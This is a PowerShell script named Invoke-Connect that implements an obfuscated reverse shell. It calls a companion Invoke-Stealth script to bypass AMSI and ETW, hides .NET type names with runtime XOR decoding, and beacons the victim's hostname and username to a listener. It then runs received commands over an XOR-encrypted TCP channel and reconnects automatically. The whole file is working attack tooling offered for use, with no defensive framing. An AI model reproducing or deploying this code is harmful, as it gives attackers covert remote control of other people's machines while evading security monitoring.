<#
.SYNOPSIS
    Obfuscated reverse shell with AMSI/ETW bypass and encrypted channel.
.DESCRIPTION
    Integrates Invoke-Stealth for evasion, then opens a TCP reverse shell
    with XOR-encrypted command I/O. Reconnects on disconnect.
    All type/method names are XOR-decoded at runtime.
.PARAMETER IP
    Listener IP address.
.PARAMETER Port
    Listener port.
.PARAMETER Key
    XOR key for command channel encryption (0-255). Default: 0xAA.
.EXAMPLE
    . .\Invoke-Connect.ps1
    Invoke-Connect -IP 192.168.1.100 -Port 4444
#>

function Invoke-Connect {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][string]$IP,
        [Parameter(Mandatory)][int]$Port,
        [int]$Key = 0xAA,
        [int]$RetrySeconds = 10,
        [int]$MaxRetries = 0
    )

    # XOR decode helper
    function d([byte[]]$e) { -join ($e | ForEach-Object { [char]($_ -bxor 0x37) }) }

    # --- Bypass ---
    if (Get-Command Invoke-Stealth -ErrorAction SilentlyContinue) {
        Invoke-Stealth
    } else {
        $stealthPath = Join-Path $PSScriptRoot 'Invoke-Stealth.ps1'
        if (Test-Path $stealthPath) {
            . $stealthPath
            Invoke-Stealth
        }
    }

    # Decoded type names
    $tcpType = d @(0x64,0x4E,0x44,0x43,0x52,0x5A,0x19,0x79,0x52,0x43,0x19,0x64,0x58,0x54,0x5C,0x52,0x43,0x44,0x19,0x63,0x54,0x47,0x74,0x5B,0x5E,0x52,0x59,0x43)
    $srType  = d @(0x64,0x4E,0x44,0x43,0x52,0x5A,0x19,0x7E,0x78,0x19,0x64,0x43,0x45,0x52,0x56,0x5A,0x65,0x52,0x56,0x53,0x52,0x45)
    $swType  = d @(0x64,0x4E,0x44,0x43,0x52,0x5A,0x19,0x7E,0x78,0x19,0x64,0x43,0x45,0x52,0x56,0x5A,0x60,0x45,0x5E,0x43,0x52,0x45)

    # XOR encrypt/decrypt string
    function xc([string]$s, [int]$k) {
        $bytes = [Text.Encoding]::UTF8.GetBytes($s)
        $out = [byte[]]::new($bytes.Length)
        for ($i = 0; $i -lt $bytes.Length; $i++) {
            $out[$i] = $bytes[$i] -bxor $k
        }
        [Convert]::ToBase64String($out)
    }
    function xd([string]$b64, [int]$k) {
        $bytes = [Convert]::FromBase64String($b64)
        $out = [byte[]]::new($bytes.Length)
        for ($i = 0; $i -lt $bytes.Length; $i++) {
            $out[$i] = $bytes[$i] -bxor $k
        }
        [Text.Encoding]::UTF8.GetString($out)
    }

    $attempt = 0
    while ($MaxRetries -eq 0 -or $attempt -lt $MaxRetries) {
        $attempt++
        try {
            $client = New-Object $tcpType($IP, $Port)
            $stream = $client.GetStream()
            $reader = New-Object $srType($stream)
            $writer = New-Object $swType($stream)
            $writer.AutoFlush = $true

            # Send hostname and user as initial beacon
            $info = "$env:COMPUTERNAME\$env:USERNAME $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
            $writer.WriteLine((xc $info $Key))

            while ($client.Connected) {
                $raw = $reader.ReadLine()
                if (-not $raw) { break }

                # Decode command
                $command = xd $raw $Key

                if ($command -eq 'exit') { $client.Close(); return }

                # Execute
                try {
                    $output = & ([ScriptBlock]::Create($command)) 2>&1 | Out-String
                } catch {
                    $output = "ERROR: $_"
                }

                if ([string]::IsNullOrEmpty($output)) { $output = "[no output]" }
                # Encrypt and send each line
                foreach ($line in $output.Split("`n")) {
                    $writer.WriteLine((xc $line $Key))
                }
                # End-of-output marker
                $writer.WriteLine((xc "<<EOF>>" $Key))
            }
        } catch {
            Write-Verbose "Connection failed: $_"
        } finally {
            if ($client) { try { $client.Close() } catch {} }
        }

        Start-Sleep -Seconds $RetrySeconds
    }
}
